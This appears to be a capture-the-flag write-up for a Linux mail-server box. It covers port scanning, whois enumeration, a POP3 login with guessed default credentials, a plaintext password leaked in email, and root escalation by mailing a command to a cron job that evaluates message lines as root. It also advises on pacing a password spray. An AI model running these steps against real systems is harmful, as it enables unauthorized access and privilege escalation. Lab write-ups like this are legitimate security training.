![cover](images/phantom/cover.jpg)

## Overview

<strong>Difficulty:</strong> Medium | <strong>OS:</strong> Linux | <strong>Points:</strong> not listed

Phantom is a mail server box. Port 43 runs whois, and Dovecot serves POP3 and IMAP. Postfix handles local mail on the loopback interface. The whois record gives us an account name. The mailbox gives us a password. Root is a cron job that reads mail and evaluates what it finds. Both flags come out of that chain.

## Recon

We scan every TCP port. The rate is high enough to finish quickly, and service names are enough to see the shape of the box.

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.112.26
PORT    STATE SERVICE
22/tcp  open  ssh
43/tcp  open  whois
110/tcp open  pop3
143/tcp open  imap
993/tcp open  imaps
995/tcp open  pop3s
```

Port 43 is the odd one. Postfix accepts mail on the loopback interface, and Dovecot serves POP3 and IMAP. There is no web port, so the mail services are the whole attack surface.

## Enumerating whois and the mailbox

A whois query for `phantom.ulfr` (`whois -h 10.10.112.26 phantom.ulfr`) answers with a static record. The record lists a sysadmin contact. That is our username hint.

The sysadmin account exists on the box, and the password matches the username: `sysadmin / sysadmin`. Dovecot uses PAM, so the mailbox opens with those credentials. The mailbox has 18 messages. Message 14 is a handover note for a maintenance window.

```bash
$ python3 -c "import poplib
p = poplib.POP3('10.10.112.26'); p.user('sysadmin'); p.pass_('sysadmin')
print(p.retr(14)[1])"
... james is covering the maintenance window, his key is J@m3sPhant0m#99 ...
```

![whois record and the mailbox handover message](images/phantom/t1_mail.png)

One operational note. Dovecot runs an anvil penalty on failed logins. Any password spray has to leave about twelve seconds between attempts, or the service starts refusing connections.

## Foothold: SSH as james

james has a real shell, and the password from the mail note works over SSH.

```bash
$ ssh james@10.10.112.26
james@phantom:~$ cat user.txt
nestcon{user_flag_a36774a44d3acad2}
```

![SSH session as james with the user flag](images/phantom/t2_user.png)

That is the user flag. We are on the box, and the next step is local enumeration.

## Privilege Escalation: the root mail processor

Root runs a cron job, `/opt/mail-processor.sh`. The script reads root's mailbox and evaluates any line that follows a `[SYSCTL]` marker. It runs as root, so the evaluated line runs as root. The box accepts mail for localhost through Postfix on the loopback interface, and james can send to it.

We send a short message to `root@localhost`. The body has the marker and one command. The command copies the root flag to /tmp.

```bash
$ python3 -c "import smtplib
m = smtplib.SMTP('127.0.0.1')
m.sendmail('james@localhost', 'root@localhost',
  'Subject: sysctl tuning\n\n[SYSCTL]\ncat /root/root.txt > /tmp/rf\n')"
```

<strong>Download:</strong> [mail_root.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/phantom/mail_root.py)

The cron interval is about a minute. When it fires, the processor reads the message, sees the marker, and evaluates the next line. Then it truncates the mailbox, so each delivery is one shot. We wait, then read the file.

```bash
$ cat /tmp/rf
nestcon{root_flag_a1c42709cd0e89a7}
```

![the mail processor running the SYSCTL payload as root](images/phantom/t3_root.png)

Both flags are in hand. /tmp has the sticky bit, so james cannot delete root owned leftovers there. Instances are disposable, so cleanup is optional.

## Attack chain

```bash
nmap --> 22 SSH, 43 whois, 110/143/993/995 mail
  |
  v
whois phantom.ulfr --> sysadmin contact
  |
  v
POP3 sysadmin/sysadmin --> message 14 --> james J@m3sPhant0m#99
  |
  v
SSH as james --> user flag
  |
  v
/opt/mail-processor.sh cron --> Postfix on loopback --> [SYSCTL] body
  |
  v
command runs as root --> /tmp/rf --> root flag
```
